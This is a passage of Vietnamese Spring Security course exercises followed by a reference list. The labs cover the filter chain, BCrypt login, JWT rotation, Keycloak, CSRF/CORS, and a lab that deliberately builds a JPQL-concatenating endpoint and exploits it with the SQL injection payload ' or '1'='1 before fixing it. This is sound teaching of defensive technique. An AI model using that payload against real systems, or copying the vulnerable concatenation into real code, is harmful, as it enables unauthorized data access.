1. **Xem filter chain**: tạo ứng dụng Spring Boot 3 với `spring-boot-starter-security`, bật `logging.level.org.springframework.security=TRACE`, gửi request và đọc thứ tự filter trong log. Thêm một `SecurityFilterChain` thứ hai cho `/api/**` và quan sát request đi vào chain nào.
2. **Form login với user trong DB**: viết `UserDetailsService` đọc từ bảng `users` (JPA), dùng BCrypt, role hierarchy, và `@PreAuthorize` kiểm tra ownership. Viết test `@WebMvcTest` với `@WithMockUser`.
3. **Tự phát hành JWT**: dùng `JwtEncoder`/`JwtDecoder` (RS256) như Phần 7.4, làm endpoint `/login` và `/refresh` với refresh token rotation lưu hash trong DB, có phát hiện dùng lại.
4. **Keycloak resource server**: chạy Keycloak bằng Docker (`quay.io/keycloak/keycloak`, chế độ `start-dev`), tạo realm, client, role; cấu hình `issuer-uri`, map `realm_access.roles`. Lấy token bằng Client Credentials qua curl và gọi API.
5. **CSRF & CORS**: tạo trang HTML ở origin khác gọi API; tái hiện lỗi preflight rồi sửa bằng `CorsConfigurationSource`. Tạo form trên một origin "evil" tấn công CSRF vào ứng dụng dùng session, và kiểm chứng Spring chặn được.
6. **SQL injection & XSS lab**: viết endpoint cố tình ghép chuỗi JPQL, khai thác bằng `' or '1'='1`, rồi sửa bằng bind parameter. Thêm header CSP và kiểm chứng trong DevTools rằng script inline bị chặn.

---

## Tài liệu tham khảo

- Spring Security Reference – https://docs.spring.io/spring-security/reference/
- Spring Boot Reference (Security) – https://docs.spring.io/spring-boot/
- Spring Authorization Server – https://spring.io/projects/spring-authorization-server
- RFC 6749 (OAuth 2.0), RFC 7636 (PKCE), RFC 7519 (JWT), RFC 7662 (Introspection), RFC 9449 (DPoP), RFC 9700 (OAuth 2.0 Security BCP) – https://datatracker.ietf.org/
- OAuth 2.0 Security Best Current Practice & OAuth 2.1 – https://oauth.net/2/ và https://oauth.net/2.1/
- OpenID Connect – https://openid.net/developers/specs/
- OWASP Top 10 – https://owasp.org/www-project-top-ten/ ; OWASP Cheat Sheet Series – https://cheatsheetseries.owasp.org/
- Keycloak Documentation – https://www.keycloak.org/documentation
- Laurentiu Spilca, *Spring Security in Action* (2nd ed.)
- ASP.NET Core Security (đối chiếu) – https://learn.microsoft.com/aspnet/core/security/
